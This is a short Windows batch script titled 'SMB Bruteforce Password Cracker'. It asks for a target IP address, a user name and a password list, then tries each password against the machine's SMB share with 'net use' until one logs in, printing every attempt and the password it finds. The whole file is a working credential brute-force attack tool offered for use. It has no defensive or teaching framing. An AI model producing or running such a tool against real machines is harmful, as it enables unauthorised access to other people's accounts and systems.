@echo off

title SMB Bruteforce Password Cracker - Karanjeet Toor
set /p ip="Enter IP Address: "
set /p user="Enter User Name: "
set /p wordlist="Enter Password List: "

for /f %%a in (%wordlist%) do (
	set pass=%%a
	call :attempt
)
echo Password not found
pause
exit

:success
echo Password Found: %pass%
net use \\%ip% /d /y >nul 2>&1
pause
exit

:attempt
net use \\%ip% /user:%user% %pass% >nul 2>&1
echo attempt: %pass%
if %errorlevel% EQU 0 goto success